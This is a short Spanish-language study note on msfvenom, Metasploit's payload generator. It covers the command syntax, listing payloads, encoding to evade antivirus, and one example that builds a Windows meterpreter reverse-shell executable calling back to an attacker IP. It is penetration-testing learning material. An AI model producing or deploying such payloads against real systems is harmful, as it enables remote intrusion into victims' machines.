
---
- Tags: #Metasploit #herramienta #payloads #explotación #shell 
---
##### QUÉ ES?

Es la herramienta de Metasploit para crear Payloads. Sirve para generar código malicios que se ejecutará en la máquina víctima, como [[REVERSE SHELLS]],[[BIND SHELLS]], etc. Además nos permite codificar el payload para evadir antivirus o generar ejecutables para diferentes sistemas.

para ver todos los payloads podemos usar:

```bash
msfvenom -l payloads
```

##### CÓMO FUNCIONA?

**Estructura Básica**
```bash
msfvenom -p <payload> LHOST=<IP> LPORT=<PUERTO> -f <formato> -o <archivo_salida>
```


-p Tipo de payload que quieres generar. Ej: windows/meterpreter/reverse_tcp
LHOST=u IP (la del atacante, donde la víctima se conectará)
LPORT=Puerto que escucharás en tu máquina
-f  Formato del archivo (exe, elf, php, python…)
-o Nombre del archivo final que vas a usar

**Ejemplo práctico**

```bash
msfvenom -p windows/meterpreter/reverse_tcp_ LHOST=192.168.100.20 LPORT=443 -f exe -o shell.exe
```

Nos genera un payload .exe para windows. 

**IMPORTANTE**

SIempre hay que verificar la arquitectura de la victima (x86, x64) para no generar payloads que no funcionen. 